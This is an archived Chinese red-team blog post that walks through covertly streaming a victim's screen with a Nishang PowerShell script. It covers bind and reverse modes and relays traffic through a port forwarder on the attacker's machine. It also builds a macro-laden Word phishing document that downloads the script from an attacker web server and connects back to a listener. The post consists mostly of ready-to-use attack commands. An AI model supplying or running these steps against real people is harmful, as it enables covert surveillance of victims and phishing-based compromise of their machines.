---
title: Use Powershell Stream a target's Desktop
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/Use_Powershell_Stream_A_Target-t_Desktop.html
published_at: '2015-12-18'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Powershell
summary: 最近Ninshang的作者又出了一个新的脚本，能够通过powershell对目标的屏幕进行实时监控。脚本地址如下：Show-TargetScreen.ps1 使用也很简单，脚本包括了reverse以及bind模式。下面是使用示例：
  0x01 Bind模式：12PS C:\Users\evi1cg\Desktop> ....
license: 版权归原作者所有
content_hash: sha256:88716ff9c1c09daf7d824e405a123c41c605d284a23be4cfc9f93551249293b9
---

> **原文标题**：Use Powershell Stream a target's Desktop
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/Use_Powershell_Stream_A_Target-t_Desktop.html>
> **发布日期**：2015-12-18 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

最近Ninshang的作者又出了一个新的脚本，能够通过powershell对目标的屏幕进行实时监控。
脚本地址如下：
[Show-TargetScreen.ps1](https://raw.githubusercontent.com/samratashok/nishang/master/Gather/Show-TargetScreen.ps1)

使用也很简单，脚本包括了reverse以及bind模式。下面是使用示例：

## 0x01 Bind模式：

```taggerscript
PS C:\Users\evi1cg\Desktop> . .\Show-TargetScreen.ps1
PS C:\Users\evi1cg\Desktop> Show-TargetScreen -Bind -Port 3333
```

然后在自己的计算机上使用火狐访问目标3333端口，结果如下图：

![C3EF18F2-4024-41BC-B0F2-753CAC7BA171.png](./images/01.webp)

## 0x02 Reverse模式

attacker：
在这里可以使用创宇的py脚本转发：[rtcp](https://github.com/knownsec/rtcp)
执行:

```css
☁  rtcp [master] python rtcp.py l:5555 l:4444
```

监听本地5555端口以及4444端口。

之后在target执行：

```taggerscript
PS C:\Users\evi1cg\Desktop> . .\Show-TargetScreen.ps1
PS C:\Users\evi1cg\Desktop> Show-TargetScreen -Reverse -IPAddress 192.168.74.1 -Port 5555
```

效果截图：

![1.png](./images/02.webp)

## 0x03 使用Powershell Client

之前在乌云发过[使用powershell Client进行有效钓鱼](http://drops.wooyun.org/tips/8568),在这里也是可以使用的，这里以Out-Word.ps1作为演示示例：

生成word文件:

```taggerscript
PS C:\Users\evi1cg\Desktop> . .\Out-Word.ps1
PS C:\Users\evi1cg\Desktop> Out-Word -PayloadURL "http://192.168.74.1/Show-TargetScreen.ps1" -Arguments "Show-TargetScre
en -Reverse -IPAddress 192.168.74.1 -Port 6666"
```

之后将Show-TargetScreen.ps1放在我们的web根目录：
测试：

![2.png](./images/03.webp)

开启监听：

```css
☁  rtcp [master] python rtcp.py l:6666 l:4444
```

当运行开启office宏的word时，我们就可对其屏幕进行监控，如下图：

![3.png](./images/04.webp)
